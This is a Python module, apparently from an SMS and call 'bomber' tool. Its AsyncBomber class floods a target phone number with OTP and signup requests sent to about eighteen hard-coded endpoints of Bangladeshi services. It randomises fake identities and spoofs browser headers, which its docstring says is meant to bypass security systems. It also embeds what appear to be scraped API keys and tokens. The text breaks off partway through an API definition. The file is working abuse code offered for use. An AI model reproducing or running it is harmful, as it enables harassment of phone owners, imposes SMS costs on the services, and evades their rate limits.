import json
import asyncio
import secrets
import time
try:
    import aiohttp
except ImportError:
    aiohttp = None
import random
import os
import logging
import re
from datetime import datetime
from urllib.parse import urlparse, urlencode
import urllib.request
import urllib.error
import ssl
from .config import G, R, Y, W, EXTERNAL_APIS_FILE
from .formatter import NumberFormatter
from .smart_api import SmartAPIController, smart_api, current_api_fmt, canonical_api_key
from .utils import generate_dynamic_ua, get_random_email, get_random_name, get_random_phone, validate_phone_number, sanitize_input


class _StdlibResponse:
    def __init__(self, status: int, body: bytes):
        self.status = status
        self._body = body

    async def text(self) -> str:
        return self._body.decode("utf-8", errors="replace")


class _StdlibRequestCtx:
    def __init__(self, method: str, url: str, headers=None, json_data=None, data=None, timeout: float = 10):
        self.method = method.upper()
        self.url = url
        self.headers = dict(headers or {})
        self.json_data = json_data
        self.data = data
        self.timeout = timeout

    async def __aenter__(self):
        return await asyncio.to_thread(self._send_sync)

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        return False

    def _send_sync(self) -> _StdlibResponse:
        body_bytes = None
        headers = dict(self.headers)
        if self.json_data is not None:
            body_bytes = json.dumps(self.json_data).encode("utf-8")
            if not any(k.lower() == "content-type" for k in headers):
                headers["Content-Type"] = "application/json; charset=UTF-8"
        elif self.data is not None:
            if isinstance(self.data, dict):
                body_bytes = urlencode(self.data).encode("utf-8")
                if not any(k.lower() == "content-type" for k in headers):
                    headers["Content-Type"] = "application/x-www-form-urlencoded"
            elif isinstance(self.data, bytes):
                body_bytes = self.data
            else:
                body_bytes = str(self.data).encode("utf-8")

        req = urllib.request.Request(self.url, data=body_bytes, headers=headers, method=self.method)
        ctx = ssl.create_default_context()
        try:
            with urllib.request.urlopen(req, timeout=self.timeout, context=ctx) as resp:
                return _StdlibResponse(resp.status, resp.read())
        except urllib.error.HTTPError as err:
            return _StdlibResponse(err.code, err.read() if err.fp else b"")


class _StdlibClientSession:
    def get(self, url, **kwargs):
        return _StdlibRequestCtx("GET", url, headers=kwargs.get("headers"), timeout=kwargs.get("timeout", 10))

    def post(self, url, **kwargs):
        return _StdlibRequestCtx("POST", url, headers=kwargs.get("headers"), json_data=kwargs.get("json"), data=kwargs.get("data"), timeout=kwargs.get("timeout", 10))

    def put(self, url, **kwargs):
        return _StdlibRequestCtx("PUT", url, headers=kwargs.get("headers"), json_data=kwargs.get("json"), data=kwargs.get("data"), timeout=kwargs.get("timeout", 10))

    def patch(self, url, **kwargs):
        return _StdlibRequestCtx("PATCH", url, headers=kwargs.get("headers"), json_data=kwargs.get("json"), data=kwargs.get("data"), timeout=kwargs.get("timeout", 10))

    async def close(self):
        return None


class AsyncBomber:
    def __init__(self, target, limit, mode='sms', stop_event=None, concurrency=50):
        if not validate_phone_number(target):
            logging.warning(f"Target phone number '{target}' failed format validation.")
        self.target = sanitize_input(target)
        self.limit = limit # 0 means infinite
        self.mode = mode
        self.sent = 0
        self.failed = 0
        self.running = True
        self.stop_event = stop_event if stop_event else asyncio.Event()
        self.log_file = f"bombing_log_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        self.session = None # aiohttp or stdlib session will be created later
        self.api_cooldowns = {} # Tracks cooldown for each API
        self.circuit_breakers = {} # Tracks consecutive failures for circuit breaking
        self.backoff_time = 30 # Initial backoff time in seconds
        self.request_batch_duration = 120 # Time in seconds to send requests before resting (2 minutes)
        self.rest_duration = 10 # Time in seconds to rest after a batch
        self.semaphore = asyncio.Semaphore(concurrency)
        self.smart = SmartAPIController(mode=self.mode)
        self.external_apis = self.load_external_apis()

        with open(self.log_file, "w") as f:
            f.write(f"Bombing Session Log - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"Target: {self.target} | Mode: {self.mode.upper()}\n")
            f.write("-" * 60 + "\n")

    async def __aenter__(self):
        self.session = aiohttp.ClientSession() if aiohttp is not None else _StdlibClientSession()
        return self

    async def __aexit__(self, exc_type, exc_val, exc_tb):
        if self.session is not None:
            await self.session.close()

    def load_external_apis(self):
        file_path = EXTERNAL_APIS_FILE
        if os.path.exists(file_path):
            try:
                with open(file_path, "r", encoding="utf-8") as f:
                    return json.load(f)
            except Exception as e:
                logging.error(f"Error loading external APIs: {e}")
        return []

    @staticmethod
    def _set_header_ci(headers: dict, key: str, value: str) -> None:
        for existing in list(headers.keys()):
            if existing.lower() == key.lower():
                del headers[existing]
        headers[key] = value

    def _merge_headers(self, url=None, extra=None):
        headers = self.get_headers(url)
        if extra:
            for k, v in extra.items():
                self._set_header_ci(headers, k, v)
        return headers

    @staticmethod
    def _render_text(text: str, phone_value: str, rand_name: str, rand_email: str, rand_phone: str, ts_val: str) -> str:
        safe_name = rand_name.replace(" ", "").lower()
        name_val = safe_name if "@" in text else rand_name
        return (
            text.replace("{phone}", phone_value)
            .replace("{randomName}", name_val)
            .replace("{randomEmail}", rand_email)
            .replace("{randomPhone}", rand_phone)
            .replace("{timestamp}", ts_val)
        )

    def _render_payload(self, template, phone_value: str):
        rand_name = f"{random.choice(['Rakib', 'Sabbir', 'Farhan', 'Arif', 'Hasan'])} {random.choice(['Khan', 'Islam', 'Ahmed', 'Hossain', 'Rahman'])}"
        rand_email = get_random_email().lower()
        rand_phone = get_random_phone()
        ts_val = str(int(time.time() * 1000))
        if isinstance(template, dict):
            rendered = {}
            for k, v in template.items():
                if isinstance(v, str):
                    rendered[k] = self._render_text(v, phone_value, rand_name, rand_email, rand_phone, ts_val)
                else:
                    rendered[k] = v
            return rendered
        if isinstance(template, str):
            return self._render_text(template, phone_value, rand_name, rand_email, rand_phone, ts_val)
        return template

    @staticmethod
    def _build_multipart_body(fields: dict):
        boundary = f"----W8FormBoundary{secrets.token_hex(8)}"
        chunks = []
        for k, v in (fields or {}).items():
            chunks.append(f"--{boundary}\r\n".encode("utf-8"))
            chunks.append(f'Content-Disposition: form-data; name="{k}"\r\n\r\n'.encode("utf-8"))
            chunks.append(str("" if v is None else v).encode("utf-8"))
            chunks.append(b"\r\n")
        chunks.append(f"--{boundary}--\r\n".encode("utf-8"))
        return b"".join(chunks), f"multipart/form-data; boundary={boundary}"

    async def _send_configured_request(self, label: str, url: str, method: str, headers: dict, body_type: str, payload, success_statuses=None):
        success_codes = success_statuses if success_statuses else [200, 201, 202]
        if isinstance(success_codes, int):
            success_codes = [success_codes]
        method = str(method or "POST").upper()
        body_type = str(body_type or "NONE").upper()

        try:
            if method == "GET":
                async with self.session.get(url, headers=headers, timeout=10) as res:
                    res_text = await res.text()
                    success = res.status in success_codes
                    await self.log_event(label, success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                    return success

            kwargs = {"headers": headers, "timeout": 10}
            if body_type == "NONE":
                pass
            elif body_type == "MULTIPART" and isinstance(payload, dict):
                mp_bytes, mp_ct = self._build_multipart_body(payload)
                self._set_header_ci(headers, "Content-Type", mp_ct)
                kwargs["data"] = mp_bytes
            elif body_type == "FORM_DATA" or "application/x-www-form-urlencoded" in next((v.lower() for k, v in headers.items() if k.lower() == "content-type"), ""):
                kwargs["data"] = payload
                self._set_header_ci(headers, "Content-Type", "application/x-www-form-urlencoded")
            elif body_type == "JSON":
                if isinstance(payload, (dict, list)):
                    kwargs["json"] = payload
                elif isinstance(payload, str):
                    try:
                        kwargs["json"] = json.loads(payload)
                    except Exception:
                        kwargs["data"] = payload.encode("utf-8")
                        self._set_header_ci(headers, "Content-Type", "application/json; charset=UTF-8")
            else:
                kwargs["data"] = payload

            req_fn = getattr(self.session, method.lower(), None)
            if req_fn is None:
                return False
            async with req_fn(url, **kwargs) as res:
                res_text = await res.text()
                success = res.status in success_codes
                await self.log_event(label, success, res.status, fmt=current_api_fmt.get(), response_text=res_text)
                return success
        except Exception as e:
            await self.log_event(label, False, "Error", fmt=current_api_fmt.get(), response_text=str(e))
            return False

    async def _execute_dex_api(self, name: str, url: str, method: str = "POST", headers=None, body_type: str = "NONE", body_data=None, body_json=None, phone_format: str = "AS_IS"):
        formatted_target = NumberFormatter.format(self.target, phone_format)
        rendered_url = self._render_payload(url, formatted_target)
        merged_headers = self._merge_headers(rendered_url, extra=headers)
        if body_data is not None:
            payload = self._render_payload(body_data, formatted_target)
        elif body_json is not None:
            payload = self._render_payload(body_json, formatted_target)
        else:
            payload = None
        return await self._send_configured_request(
            name,
            rendered_url,
            method,
            merged_headers,
            body_type,
            payload,
            success_statuses=[200, 201, 202],
        )

    async def run_external_api(self, api_config):
        name = api_config.get("name", "Unknown External API")
        phone_fmt = api_config.get("phone_format", "AS_IS")
        formatted_target = NumberFormatter.format(self.target, phone_fmt)
        url = self._render_payload(api_config.get("url", ""), formatted_target)
        method = api_config.get("method", "POST").upper()
        payload_template = api_config.get("payload", {})
        extra_headers = api_config.get("headers", {})
        content_type = api_config.get("content_type", "json").lower()
        body_type = api_config.get("body_type", "FORM_DATA" if content_type == "form" else "JSON").upper()

        payload = self._render_payload(payload_template, formatted_target)
        headers = self._merge_headers(url, extra=extra_headers)
        success_statuses = api_config.get("success_status", [200, 201, 202])
        return await self._send_configured_request(
            f"[EXT] {name}",
            url,
            method,
            headers,
            body_type,
            payload,
            success_statuses=success_statuses,
        )

    def get_headers(self, url=None, extra=None):
        """Generates advanced, dynamic, and platform-specific headers to bypass modern security systems."""
        user_agent = generate_dynamic_ua()

        platform = "Unknown"
        if "iPhone" in user_agent or "iPad" in user_agent: platform = "iOS"
        elif "Android" in user_agent: platform = "Android"
        elif "Windows NT" in user_agent: platform = "Windows"
        elif "Macintosh" in user_agent: platform = "macOS"
        elif "Linux" in user_agent: platform = "Linux"

        chrome_match = re.search(r'Chrome/(\d+)', user_agent)
        chrome_v = chrome_match.group(1) if chrome_match else "132"

        sec_ch_ua = f'"Not_A Brand";v="8", "Chromium";v="{chrome_v}", "Google Chrome";v="{chrome_v}"'
        sec_ch_ua_mobile = "?1" if platform in ["iOS", "Android"] else "?0"
        sec_ch_ua_platform = f'"{platform}"'

        headers = {
            "User-Agent": user_agent,
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": random.choice(["en-US,en;q=0.9", "en-GB,en;q=0.8", "en-US,en;q=0.9,bn;q=0.8", "bn-BD,bn;q=0.9,en-US;q=0.8,en;q=0.7"]),
            "Accept-Encoding": "gzip, deflate, br, zstd",
            "Content-Type": "application/json; charset=UTF-8",
            "Connection": "keep-alive",
            "Sec-Ch-Ua": sec_ch_ua,
            "Sec-Ch-Ua-Mobile": sec_ch_ua_mobile,
            "Sec-Ch-Ua-Platform": sec_ch_ua_platform,
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "same-site" if url and "facebook.com" not in url else "cross-site",
            "DNT": "1",
            "Upgrade-Insecure-Requests": "1",
            "Cache-Control": "no-cache",
            "Pragma": "no-cache",
            "X-Requested-With": "XMLHttpRequest"
        }

        if url:
            parsed = urlparse(url)
            headers["Host"] = parsed.netloc
            headers["Origin"] = f"{parsed.scheme}://{parsed.netloc}"
            headers["Referer"] = f"{parsed.scheme}://{parsed.netloc}/"

        if extra:
            for k, v in extra.items():
                self._set_header_ci(headers, k, v)

        return headers

    async def log_event(self, api_name, success, status_code=None, fmt=None, response_text=None):
        if success and response_text:
            failure_keywords = ["failed", "error", "invalid", "limit", "wrong", "denied", "blocked", "unauthorized", "forbidden"]
            if any(kw in response_text.lower() for kw in failure_keywords):
                success = False
                status_code = f"FakeSuccess({status_code})"

        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        status = f"{G}SUCCESS{W}" if success else f"{R}FAILED{W}"

        log_entry = f"[{timestamp}] API: {api_name:20} | Status: {status:15} | Code: {str(status_code):10} | Format: {str(fmt):10}\n"
        if response_text and not success:
            log_entry += f"    Response: {response_text[:100]}...\n"

        with open(self.log_file, "a") as f:
            f.write(log_entry)

        if success:
            self.sent += 1
            if fmt is not None: self.smart.report_result(api_name, fmt, True, status_code)
            color = G
            icon = "✓"
        else:
            self.failed += 1
            if fmt is not None: self.smart.report_result(api_name, fmt, False, status_code)
            color = R
            icon = "✗"

        print(f"{W}[{timestamp}] {color}[{icon}] {api_name:20} {W}| {color}{status:7} {W}| Code: {Y}{status_code}{W}")

        if not success and status_code and status_code != "Error":
            self.api_cooldowns[canonical_api_key(api_name)] = asyncio.get_event_loop().time() + 60

    async def bomb_task(self):
        """Main task that selects and runs APIs in a loop."""
        if str(self.mode).lower() == "call":
            api_methods = [getattr(self, m) for m in dir(self) if m.startswith('api_dex_call_')]
        else:
            api_methods = [getattr(self, m) for m in dir(self) if m.startswith('api_') and not m.startswith('api_dex_call_')]
        ext_apis = [a for a in (self.external_apis if hasattr(self, 'external_apis') else []) if str(a.get("mode", "sms")).lower() == str(self.mode).lower()]

        if not api_methods and not ext_apis:
            logging.error(f"{R}[!] No APIs found to run!{W}")
            return

        start_time = asyncio.get_event_loop().time()

        while self.running and (self.limit == 0 or self.sent < self.limit):
            if self.stop_event.is_set():
                break

            current_time = asyncio.get_event_loop().time()
            if current_time - start_time > self.request_batch_duration:
                logging.info(f"{Y}[*] Resting for {self.rest_duration} seconds...{W}")
                await asyncio.sleep(self.rest_duration)
                start_time = asyncio.get_event_loop().time()

            use_external = ext_apis and (not api_methods or random.random() < 0.5)

            if use_external and ext_apis:
                ext_config = random.choice(ext_apis)
                api_name = ext_config.get("name", "External API")
                cooldown_key = canonical_api_key(api_name)

                if cooldown_key in self.api_cooldowns:
                    if current_time < self.api_cooldowns[cooldown_key]:
                        continue
                    else:
                        del self.api_cooldowns[cooldown_key]

                async with self.semaphore:
                    try:
                        await self.run_external_api(ext_config)
                    except Exception as e:
                        logging.debug(f"Error running external API {api_name}: {e}")
            else:
                if not api_methods:
                    continue
                method = random.choice(api_methods)
                api_name = method.__name__
                cooldown_key = canonical_api_key(api_name)

                if cooldown_key in self.api_cooldowns:
                    if current_time < self.api_cooldowns[cooldown_key]:
                        continue
                    else:
                        del self.api_cooldowns[cooldown_key]

                async with self.semaphore:
                    try:
                        await method()
                    except Exception as e:
                        logging.debug(f"Error running {api_name}: {e}")

            await asyncio.sleep(random.uniform(0.5, 2.0))


    # SMS APIs (extracted cleanly from dex_extract/classes.dex)

    @smart_api
    async def api_dex_sms_1(self):
        url = "https://api.redx.com.bd:443/v1/user/signup"
        return await self._execute_dex_api(
            'API1 - RedX Signup',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'name': '{phone}', 'service': 'redx', 'phoneNumber': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_2(self):
        url = "https://api.khaasfood.com/api/app/one-time-passwords/token?username={phone}"
        return await self._execute_dex_api(
            'API2 - KhaasFood OTP',
            url,
            method='GET',
            headers={'User-Agent': 'Mozilla/5.0 (Linux; Android 13; GM1917 Build/SP1A.210812.016; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/130.0.6723.58 Mobile Safari/537.36', 'Accept': 'application/json, text/plain, */*', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'sec-ch-ua-platform': '"Android"', 'authorization': 'Bearer null', 'sec-ch-ua': '"Chromium";v="130", "Android WebView";v="130", "Not?A_Brand";v="99"', 'sec-ch-ua-mobile': '?1', 'origin': 'https://localhost', 'x-requested-with': 'com.khaasfood', 'sec-fetch-site': 'cross-site', 'sec-fetch-mode': 'cors', 'sec-fetch-dest': 'empty', 'referer': 'https://localhost/', 'accept-language': 'en-US,en;q=0.9', 'priority': 'u=1, i'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_3(self):
        url = "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en"
        return await self._execute_dex_api(
            'API3 - Bioscope Login',
            url,
            method='POST',
            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': '', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://www.bioscopeplus.com', 'pragma': 'no-cache', 'priority': 'u=1, i', 'referer': 'https://www.bioscopeplus.com/', 'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"', 'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"', 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'cross-site', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data={'number': '{phone}'},
            body_json=None,
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_4(self):
        url = "https://bikroy.com/data/phone_number_login/verifications/phone_login?phone={phone}"
        return await self._execute_dex_api(
            'API4 - Bikroy Phone Login',
            url,
            method='GET',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en', 'application-name': 'web', 'priority': 'u=1, i', 'referer': 'https://bikroy.com/en?login-modal=true&redirect-url=/en', 'sec-ch-ua': '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"', 'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"', 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-origin', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_5(self):
        url = "https://billing.proiojon.com/api/v1/auth/sign-up"
        return await self._execute_dex_api(
            'API5 - Proiojon Signup',
            url,
            method='POST',
            headers={'accept': '*/*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': 'Bearer null', 'cache-control': 'no-cache', 'content-type': 'application/json; charset=UTF-8', 'latitude': '"23.542089492895155"', 'longitude': '"89.1771454546833"', 'origin': 'https://proiojon.com', 'pragma': 'no-cache', 'priority': 'u=1, i', 'referer': 'https://proiojon.com/', 'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"', 'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"', 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-site', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36', 'x-localization': 'en', 'zoneid': '[2]'},
            body_type='JSON',
            body_data=None,
            body_json='{"name":"{randomName}","phone":"{phone}","email":"{randomEmail}","password":"password123","ref_code":""}',
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_6(self):
        url = "https://admin.beautybooth.com.bd/api/v2/auth/signup"
        return await self._execute_dex_api(
            'API6 - BeautyBooth Signup',
            url,
            method='POST',
            headers={'User-Agent': 'Dart/2.19 (dart:io)', 'Accept': 'application/json', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json; charset=utf-8'},
            body_type='JSON',
            body_data={'phone': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_7(self):
        url = "https://developer.medha.info/api/send-otp"
        return await self._execute_dex_api(
            'API7 - Medha OTP',
            url,
            method='POST',
            headers={'User-Agent': 'Dart/3.2 (dart:io)', 'Accept-Encoding': 'gzip', 'content-type': 'application/json; charset=utf-8', 'authorization': 'Bearer'},
            body_type='JSON',
            body_data={'phone': '880{phone}', 'is_register': '1'},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO_AND_880',
        )

    @smart_api
    async def api_dex_sms_8(self):
        url = "https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en"
        return await self._execute_dex_api(
            'API8 - Deeptoplay Login',
            url,
            method='POST',
            headers={'accept': 'application/json', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'authorization': '', 'cache-control': 'no-cache', 'content-type': 'application/json', 'origin': 'https://www.deeptoplay.com', 'pragma': 'no-cache', 'priority': 'u=1, i', 'referer': 'https://www.deeptoplay.com/', 'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"', 'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"', 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-site', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data={'number': '{phone}'},
            body_json=None,
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_9(self):
        url = "https://webapi.robi.com.bd/v1/account/register/otp"
        return await self._execute_dex_api(
            'API9 - Robi OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='JSON',
            body_data={'phone_number': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_10(self):
        url = "https://api.arogga.com/auth/v1/sms/send/?f=web&b=Chrome&v=122.0.0.0&os=Windows&osv=10"
        return await self._execute_dex_api(
            'API10 - Arogga SMS',
            url,
            method='POST',
            headers={'authority': 'api.arogga.com', 'accept': '*/*', 'accept-language': 'en-US,en;q=0.9', 'content-type': 'multipart/form-data; boundary=----WebKitFormBoundaryYpsCATbORcIEoBtS', 'origin': 'https://www.arogga.com', 'referer': 'https://www.arogga.com/', 'sec-ch-ua': '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"', 'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"', 'sec-fetch-dest': 'empty', 'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-site', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36'},
            body_type='MULTIPART',
            body_data={'mobile': '{phone}', 'fcmToken': '', 'referral': ''},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_11(self):
        url = "https://api.mygp.cinematic.mobi/api/v1/send-common-otp/88{phone}/"
        return await self._execute_dex_api(
            'API11 - MyGP OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/json'},
            body_type='NONE',
            body_data=None,
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_12(self):
        url = "https://www.bdstall.com/userRegistration/save_otp_info/"
        return await self._execute_dex_api(
            'API12 - BDSTall OTP',
            url,
            method='POST',
            headers={'Content-Type': 'application/x-www-form-urlencoded'},
            body_type='FORM_DATA',
            body_data={'UserTypeID': '2', 'RequestType': '1', 'Name': 'Md', 'Mobile': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_13(self):
        url = "https://bcsexamaid.com/api/generateotp"
        return await self._execute_dex_api(
            'API13 - BCS Exam OTP',
            url,
            method='POST',
            headers={'User-Agent': 'Dart/3.1 (dart:io)', 'Accept': 'application/json', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/json; charset=utf-8'},
            body_type='JSON',
            body_data={'mobile': '{phone}', 'softtoken': 'Rifat.Admin.2022'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_14(self):
        url = "https://doctorlivebd.com/api/patient/auth/otpsend"
        return await self._execute_dex_api(
            'API14 - DoctorLive OTP',
            url,
            method='POST',
            headers={'User-Agent': 'okhttp/4.10.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'Content-Type': 'application/x-www-form-urlencoded'},
            body_type='FORM_DATA',
            body_data={'country_code': '880', 'mobile': '{phone}'},
            body_json=None,
            phone_format='REMOVE_LEADING_ZERO',
        )

    @smart_api
    async def api_dex_sms_15(self):
        url = "https://accountkit.sheba.xyz/api/shoot-otp"
        return await self._execute_dex_api(
            'API15 - Sheba OTP',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'cache-control': 'no-cache', 'content-type': 'application/json;charset=UTF-8', 'custom-headers': '{"portal-name":"customer-web"}', 'origin': 'https://www.sheba.xyz', 'portal-name': 'customer-web', 'pragma': 'no-cache', 'referer': 'https://www.sheba.xyz/', 'turnstile-token': '1.a9r_Np5m41I5pTpMWMjCOl5P3-zmzRh1hLWaq1gtpDMP9TA1zr3Ws7JzugVEmDIylE93-TpfixBtq2dh2zfST1MAB8GV63YjQFjlSjaetOegH62z4I___BcY1_Zs1uBpDR9fcQkaIdyeYhVaOV84Y4IEBl76W6HoW-er3b2WT9UvvzjyvPf1jST_QLmaEVzO8i7gwyWpMp1EJeYr7kw8ABCSFWRjxMCI-KAiiXBAvRgGRezPin1KpCCgy_feJc9PrrjqH9tQUODTlvXqM00oxI8HPNosc9wyOIn0T_E3ppo1TUqGgEaeRDNWbHnzfrZnYVOessbShD59JNnHSsG8KTLMEWujGPVqNrEO0TKG9O0bCuulfppk52rtAnB1QLgKI2ATD9G7Y2n96LP4gTMESjTzHk_CZvZGXLxzbcX84X2rHCNgrSdUsYb1_VV4Lprp0zVoza-nRe-o4kgTW98fjh6neUO-dWEhtRLvvW-8eoFRnRmMTcVgR9yPL5pTYfBgbRYNAyywYhDIEn-j4WlFpZ8_JeSHuKIVU-qfODpr5i47-QYHpVq2esZj-Fuzd6vB2C2G-fBZ_BVKsNIlPtca0D-cf_EX5qgIlVgq0gM0-thEbwjY8-4QbRQQFgDwlMoPh0WT7LHmNR-2K_fZQegSzlLei3yq3oLoHIaSQ9Efr4M.D7kIKR3eVSMV-VkZv2mOCg.a72715504618abdbf643885c5ec30e09dae6d031bce4d931f931c70b8afaabc6', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data=None,
            body_json='{"mobile":"{phone}","app_id":"8329815A6D1AE6DD","api_token":"nc32Ki0rmPdAP5cnV1vhzg32bEo97zs29WVKFuoxW7z2TNNJsDk6URaMuY64"}',
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_16(self):
        url = "https://api.apex4u.com/api/auth/login"
        return await self._execute_dex_api(
            'API16 - Apex4U Login',
            url,
            method='POST',
            headers={'accept': 'application/json, text/plain, */*', 'accept-language': 'en-US,en;q=0.9,ru;q=0.8', 'content-type': 'application/json', 'origin': 'https://apex4u.com', 'referer': 'https://apex4u.com/', 'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36'},
            body_type='JSON',
            body_data={'phoneNumber': '{phone}'},
            body_json=None,
            phone_format='AS_IS',
        )

    @smart_api
    async def api_dex_sms_17(self):
        url = "https://offers.sindabad.com/api/mobile-otp"
        return await self._execute_dex_api(
            'API17 - Sindabad OTP',
            url,
            method='POST',
            headers={'Accept': 'application/json, text/plain, */*', 'Accept-Language': 'en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6', 'Authorization': 'Bearer ODdweWQ2OTJwbDNiYjR6azMyazJpenBrdHQ2MjYybnZhc2luZGFiYWRjb21tb3ppbGxhNTAgd2luZG93cyBudCAxMDAgd2luNjQgeDY0IGFwcGxld2Via2l0NTM3MzYga2h0bWwgbGlrZSBnZWNrbyBjaHJvbWUxNDMwMDAgc2FmYXJpNTM3MzZiYW5kb3JjOTRlNjdmYjJhNTlhZjNiNmZhMjFmMjQ0NjNiMjA2MQ==', 'Cache-Control': 'no-cache', 'Connection': 'keep-alive', 'Content-Type': 'application/json', 'Origin': 'https://sindabad.com', 'Pragma': 'no-cache', 'Referer': 'https://sindabad.com/', 'Sec-Fetch-Dest': 'empty', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Site': 'same-site', 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36', 'sec-ch-ua': '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"', 'sec-ch-ua-mobile': '?0', 'sec-ch-ua-platform': '"Windows"'},
            body_type='JSON',
            body_data={'key': 'c94e67fb2a59af3b6fa21f24463b2061', 'mobile': '{phone}'},
            body_json=None,
            phone_format='WITH_PLUS_88',
        )

    @smart_api
    async def api_dex_sms_18(self):
        url = "https://app.kireibd.com/api/v2/send-login-otp"
        return await self._execute_dex_api(
            'API18 - Kirei OTP',
            url,
            method='POST',
            headers={'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36', 'Content-Type': 'application/json', 'x-xsrf-token': 'eyJpdiI6Imh2dU9zVk9rQUR5TjlsQVBvd2F2cVE9PSIsInZhbHVlIjoiQlZUdXlHcmpES2FGUXBja1dZbUZXZG9MVksreEwxa1ZzZGgzYml3MHIxMmlraURSTjVLUnpPY0ZEeEJmSldqNGNaOG5rc0FNYkVDMlJqakJmZGVlckdvNVFobnBzTFpOSnpsbVZENlVvUW5JSHhvMkYxd1VKcG9Zc0tmTUlEdUQiLCJtYWMiOiJiZjIwNmQ0OWNlZTFiYWMyZWQ4YWRmMTEzYjAwNWFkOTNmOTgzMzRiODJlZWMxOWM0MTFhOGNkODhjNzQzZWQxIiwidGFnIjoiIn0='},
